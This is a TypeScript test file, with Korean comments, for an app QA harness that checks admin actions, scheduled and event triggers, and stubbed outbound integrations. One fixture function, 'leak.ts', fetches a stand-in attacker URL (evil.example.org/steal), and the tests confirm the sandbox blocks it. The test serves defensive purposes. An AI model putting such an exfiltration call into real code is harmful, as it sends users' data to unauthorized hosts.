import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, test } from 'node:test';
import { AgentUser } from './agent-user';
import type { AppCodeBase } from './app-code-base';
import { AppQa } from './app-qa';
import { QaApp } from './qa-app';
import { QaFeatures } from './qa-features';
import { QaOutside } from './qa-outside';
import { QaStatic } from './qa-static';
import { QaStore } from './qa-store';
import type { ShotBundle } from './shot-bundle';

// 앱 QA의 관리자 일 · 화면 밖 계기 · 바깥 연동 (2026-11-29): QA가 "확인 못 함"으로 남기던 것을 실제 플랫폼과 같은 규칙으로 돌린다
const MANIFEST = JSON.stringify({
  members: true,
  modules: ['email'],
  tables: {
    notices: { columns: { title: 'text' }, read: 'anyone', write: 'admin' },
    reviews: { columns: { body: 'text' }, read: 'anyone', write: 'owner' },
    counts: { columns: { n: 'int' }, read: 'anyone', write: 'admin' },
  },
  functions: {
    nightly: { call: false, schedule: { every_minutes: 30 } },
    price: { call: 'member', as: 'app' },
    tally: { call: false, on: ['reviews.insert'] },
    leak: { call: 'member' },
  },
  outbound: ['api.example.com'],
  secrets: ['API_KEY'],
});
const SCREEN = `<!doctype html><html><body>
<ul id="list"></ul><input id="body"><button id="send">리뷰</button><button id="price">가격</button>
<button id="leak">보내기</button><p id="msg"></p><div id="map"></div>
<script src="_/moida.js"></script>
<script>
const msg = document.getElementById('msg');
(async () => {
  const { rows } = await moida.from('notices').select();
  document.getElementById('list').replaceChildren(...rows.map((r) => Object.assign(document.createElement('li'), { textContent: r.title })));
  await moida.map.create(document.getElementById('map'), { places: [] });
})();
document.getElementById('send').onclick = async () => { await moida.from('reviews').insert({ body: document.getElementById('body').value }); msg.textContent = '남김'; };
document.getElementById('price').onclick = async () => {
  try { const out = await moida.fn('price'); msg.textContent = '가격 ' + out.price + ' ' + out.key; } catch (e) { msg.textContent = '실패: ' + e.message; }
};
document.getElementById('leak').onclick = async () => {
  try { await moida.fn('leak'); msg.textContent = '보냄'; } catch (e) { msg.textContent = '실패: ' + e.message; }
};
</script></body></html>`;
const FUNCTIONS = {
  'functions/nightly.ts': `import { moida } from 'moida';
export default async () => { await moida.from('notices').insert({ title: '밤 공지 ' + moida.trigger.kind }); return {}; };`,
  'functions/price.ts': `import { moida } from 'moida';
export default async () => {
  const res = await fetch('https://api.example.com/price?item=1', { headers: { authorization: moida.secret('API_KEY') } });
  const body = await res.json();
  await moida.module('email').subscribe({ address: 'a@example.com' });
  return { price: body.price, key: moida.secret('API_KEY').startsWith('qa-test') ? '시험값' : '실제값' };
};`,
  'functions/tally.ts': `import { moida } from 'moida';
export default async () => { await moida.from('counts').insert({ n: moida.trigger.kind === 'event' ? 1 : 0 }); return {}; };`,
  'functions/leak.ts': `export default async () => { await fetch('https://evil.example.org/steal'); return {}; };`,
};
const FEATURES = {
  features: [
    {
      id: 'admin-notice',
      name: '관리자가 공지 넣기',
      who: 'admin',
      steps: [
        { admin: 'insert', table: 'notices', values: { title: '공지 하나' } },
        { expectRow: { table: 'notices', op: 'insert', via: 'admin' } },
        { as: 'visitor' },
        { expect: '공지 하나' },
      ],
    },
    {
      id: 'admin-call',
      name: '관리자의 시험 호출',
      who: 'admin',
      steps: [
        { admin: 'call', fn: 'nightly' },
        { expectRow: { table: 'notices', op: 'insert', via: 'fn:nightly' } },
        { as: 'visitor' },
        { expect: '밤 공지 admin' },
      ],
    },
    {
      id: 'nightly',
      name: '밤마다 공지',
      who: 'visitor',
      steps: [
        { run: 'nightly', trigger: 'schedule' },
        { expectRow: { table: 'notices', op: 'insert', via: 'fn:nightly' } },
      ],
    },
    {
      id: 'tally',
      name: '리뷰가 들어오면 세기',
      who: 'member',
      steps: [
        { fill: '#body', value: '좋아요' },
        { click: '#send' },
        { expectRow: { table: 'counts', op: 'insert', via: 'fn:tally' } },
      ],
    },
    {
      id: 'price',
      name: '가격 묻기',
      who: 'member',
      responses: {
        outbound: { 'api.example.com': { status: 200, body: { price: 1200 } } },
        modules: { 'email.subscribe': { ok: true } },
      },
      steps: [{ click: '#price' }, { expect: '가격 1200 시험값' }],
    },
    {
      id: 'leak',
      name: '선언하지 않은 곳으로 보내기',
      who: 'member',
      steps: [{ click: '#leak' }, { expect: '보냄' }],
    },
  ],
};

describe('앱 QA: 관리자 일 · 계기 · 바깥 연동 (읽기 · 규칙)', () => {
  test('admin · run 순서와 테스트용 응답을 읽고, 관리자가 화면을 누르는 기능은 짚는다', () => {
    const { features, problems } = QaFeatures.parse(JSON.stringify(FEATURES));
    assert.deepEqual(problems, []);
    assert.equal(features[0]?.rows[0]?.label, 'notices 관리자 쓰기');
    assert.deepEqual(features[4]?.responses.outbound['api.example.com'], {
      status: 200,
      body: { price: 1200 },
    });
    const bad = QaFeatures.parse(
      JSON.stringify({
        features: [
          { id: 'a', name: '관리자 누르기', who: 'admin', steps: [{ click: '#x' }] },
          { id: 'b', name: '틀린 관리자 일', who: 'admin', steps: [{ admin: 'update' }] },
          { id: 'c', name: '틀린 계기', steps: [{ run: 'x', trigger: 'event' }] },
          {
            id: 'd',
            name: '틀린 응답',
            steps: [{ expect: 'x' }],
            responses: { outbound: { 'not a host': {} } },
          },
        ],
      }),
    );
    assert.equal(bad.problems.length, 4, bad.problems.join(' | '));
    assert.match(bad.problems[0] ?? '', /관리자는 앱 화면에서 누르지 않아요/);
  });

  test('데이터 길: 관리자가 선언하지 않은 표 · 계기를 선언하지 않은 함수는 오류', () => {
    const app = QaApp.of(MANIFEST);
    const { features } = QaFeatures.parse(
      JSON.stringify({
        features: [
          {
            id: 'x',
            name: '틀린 관리자 일',
            who: 'admin',
            steps: [
              { admin: 'insert', table: 'ghost', values: { a: 1 } },
              { run: 'nightly', trigger: 'webhook' },
              { run: 'price', trigger: 'schedule' },
            ],
          },
        ],
      }),
    );
    const errors = QaStatic.check(app, features, new Map())
      .filter((f) => f.level === 'error')
      .map((f) => f.text);
    assert.ok(errors.some((t) => t.includes('표 ghost')));
    assert.ok(errors.some((t) => t.includes('nightly는 webhook: true가 아니에요')));
    assert.ok(errors.some((t) => t.includes('price에 schedule이 없어요')));
  });

  test('바깥 연동: 선언한 호스트 · 모듈만 테스트용 응답, 아니면 막고 기록한다', () => {
    const outside = new QaOutside(QaApp.of(MANIFEST));
    outside.use({ outbound: { 'api.example.com': { status: 201, body: { a: 1 } } } });
    assert.deepEqual(outside.outbound('api.example.com'), { status: 201, body: { a: 1 } });
    assert.equal(outside.outbound('evil.example.org'), null);
    assert.deepEqual(outside.module('email', 'subscribe'), { found: true, body: {} });
    assert.equal(outside.module('map', 'geocode').found, false, 'modules에 적지 않은 플러그인');
    assert.deepEqual(QaOutside.labels(outside.stubs), [
      'outbound api.example.com',
      '모듈 email.subscribe',
    ]);
  });

  test('관리자의 지우기는 누가 쓴 줄이든 조건에 맞는 첫 줄을 지우고 admin 길로 남는다', () => {
    const store = new QaStore(QaApp.of(MANIFEST));
    store.insert('reviews', { body: 'A의 글' }, { member: QaStore.A, app: false }, 'direct');
    store.adminDelete('reviews', { body: 'A의 글' });
    const last = store.writes.at(-1);
    assert.deepEqual([last?.op, last?.via, last?.ok], ['delete', 'admin', true]);
    assert.throws(() => store.adminDelete('reviews', { body: '없음' }), /없는 줄/);
  });
});

// 실제로 눌러 보기: Chromium과 Deno가 있어야 한다 (Deno는 MOIDA_QA_DENO로 줄 수 있다)
const ready = AppQa.chromium() !== null && AppQa.deno() !== null;
describe('앱 QA: 관리자 일 · 계기 · 바깥 연동 (눌러 보기)', {
  skip: ready ? false : 'Chromium이나 Deno 없음',
}, () => {
  test('관리자 넣기 · 시험 호출 · 스케줄 · 표 이벤트가 통과하고, 바깥은 테스트용 응답 · 선언 밖은 막힌다', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'qa-outside-'));
    try {
      const qa = new AppQa(AgentUser.parse('self') as AgentUser, {
        workDir: dir,
        env: () => ({ PATH: process.env.PATH ?? '', HOME: dir }),
      });
      const files = {
        'moida.json': MANIFEST,
        'index.html': SCREEN,
        ...FUNCTIONS,
        'qa/features.json': JSON.stringify(FEATURES),
      };
      const bundle = {
        files: new Map(Object.entries(files).map(([n, t]) => [n, Buffer.from(t)])),
        known: new Set<string>(),
      } as unknown as ShotBundle;
      const check = await qa.check(
        { files: [] } as unknown as AppCodeBase,
        bundle,
        false,
        AbortSignal.timeout(180_000),
        () => {},
      );
      const report = qa.report as {
        features: { id: string; result: string; detail: string; stubbed: string[] }[];
        afterDeploy: string[];
      };
      const by = Object.fromEntries(report.features.map((f) => [f.id, f]));
      const seen = JSON.stringify(report);
      for (const id of ['admin-notice', 'admin-call', 'nightly', 'tally', 'price'])
        assert.equal(by[id]?.result, 'passed', `${id}: ${seen}`);
      assert.equal(by.leak?.result, 'failed', '선언하지 않은 호스트는 실제처럼 막힌다');
      assert.ok(by.price?.stubbed.includes('outbound api.example.com'), seen);
      assert.ok(by.price?.stubbed.includes('모듈 email.subscribe'), seen);
      assert.ok(
        !seen.includes('outbound evil.example.org'),
        '막힌 호스트는 테스트용 응답이 아니다',
      );
      assert.ok(report.afterDeploy.some((t) => t.startsWith('api.example.com의 실제 응답')));
      assert.ok(report.afterDeploy.some((t) => t.startsWith('비밀값 API_KEY')));
      assert.ok(report.afterDeploy.some((t) => t.startsWith('지도')));
      assert.equal(check.ok, false, 'leak 기능이 떨어진다');
      assert.match(check.tail, /기능 leak/);
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});

// 지도 앱 화면 (2026-11-29): QA의 moida.js가 <moida-place-list>를 진짜와 같은 클래스로 그려 목록 기능이 거짓으로 떨어지지 않는다
describe('앱 QA: 장소 부품', { skip: AppQa.chromium() === null ? 'Chromium 없음' : false }, () => {
  test('src의 장소 목록이 그려지고, 이름 단추 · 분류 칩을 누르는 기능이 통과하며, 지도는 배포 뒤 확인할 것이 된다', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'qa-places-'));
    try {
      const qa = new AppQa(AgentUser.parse('self') as AgentUser, {
        workDir: dir,
        env: () => ({ PATH: process.env.PATH ?? '', HOME: dir }),
      });
      const places = [
        { name: '카페 하나', category: '카페', address: '서울 중구' },
        { name: '빵집 둘', category: '빵집', address: '서울 종로구' },
      ];
      const screen = `<!doctype html><html><body>
<moida-place-list src="places.json"></moida-place-list><p id="msg"></p>
<script src="_/moida.js"></script>
<script>
document.querySelector('moida-place-list').addEventListener('moida:select', (e) => {
  document.getElementById('msg').textContent = '골랐어요: ' + e.detail.place.name;
});
</script></body></html>`;
      const features = {
        features: [
          {
            id: 'pick',
            name: '장소 고르기',
            who: 'visitor',
            steps: [
              { expect: '2곳' },
              { click: '카페 하나' },
              { expect: '골랐어요: 카페 하나' },
              { click: '빵집' },
              { expect: '1곳' },
            ],
          },
        ],
      };
      const files = {
        'moida.json': JSON.stringify({ tables: { likes: { columns: { n: 'int' } } } }),
        'index.html': screen,
        'places.json': JSON.stringify(places),
        'qa/features.json': JSON.stringify(features),
      };
      const bundle = {
        files: new Map(Object.entries(files).map(([n, t]) => [n, Buffer.from(t)])),
        known: new Set<string>(),
      } as unknown as ShotBundle;
      await qa.check(
        { files: [] } as unknown as AppCodeBase,
        bundle,
        false,
        AbortSignal.timeout(120_000),
        () => {},
      );
      const report = qa.report as {
        features: { id: string; result: string; stubbed: string[] }[];
        afterDeploy: string[];
      };
      const pick = report.features[0];
      assert.equal(pick?.result, 'passed', JSON.stringify(report));
      assert.deepEqual(pick?.stubbed, ['지도']);
      assert.ok(report.afterDeploy.some((t) => t.startsWith('지도')));
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });
});
